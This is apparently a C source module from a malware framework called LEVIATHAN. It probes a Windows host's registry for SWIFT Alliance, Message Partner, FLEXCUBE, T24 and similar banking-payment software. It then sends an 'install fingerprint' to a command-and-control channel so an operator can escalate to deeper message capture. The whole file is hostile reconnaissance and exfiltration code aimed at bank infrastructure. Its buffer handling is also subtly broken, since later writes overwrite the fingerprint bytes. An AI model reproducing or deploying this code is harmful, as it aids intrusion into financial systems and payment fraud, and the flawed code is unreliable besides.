/*
 * LEVIATHAN — SWIFT SNIFFER (Tier 8, Economic)
 * SWIFT / ISO-20022 message capture dispatcher. Probes for the
 * presence of SWIFT Alliance Access, Message Partner, or gpi-link
 * installs on the host (via registry key existence) and emits a small
 * "install fingerprint" so the operator can confirm the host is part
 * of the SWIFT messaging fabric.
 *
 * Does NOT read MT/MX messages themselves — only declares that the
 * banking-messaging stack is present, so the operator can decide
 * whether to authorize a deeper capture role.
 */

#include "../include/roles.h"

static const char *g_swift_keys[] = {
    "SOFTWARE\\SWIFT\\Alliance Access",
    "SOFTWARE\\SWIFT\\Alliance Web Platform",
    "SOFTWARE\\SWIFT\\MessagePartner",
    "SOFTWARE\\Oracle\\FLEXCUBE",
    "SOFTWARE\\Temenos\\T24",
    "SOFTWARE\\ pinnacle\\ PaymentsHub",
    NULL
};

void lv_role_swift_sniffer(void) {
    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x53575054;       /* "SWPT" */
    p += 4;

    u32 detected = 0;
    HKEY root = HKEY_LOCAL_MACHINE;
    HKEY opened = NULL;
    for (u32 i = 0; g_swift_keys[i] && p + 1 < sizeof(digest); i++) {
        if (RegOpenKeyExA(root, g_swift_keys[i], 0, KEY_READ, &opened) ==
            ERROR_SUCCESS) {
            detected++;
            digest[p++] = (u8)i;     /* install-fingerprint index */
            RegCloseKey(opened);
            opened = NULL;
        }
    }

    *(u32 *)(digest + 4) = detected;
    *(u64 *)(digest + 8) = GetTickCount64();
    p = 16;

    lv_c2_send(digest, p);
}
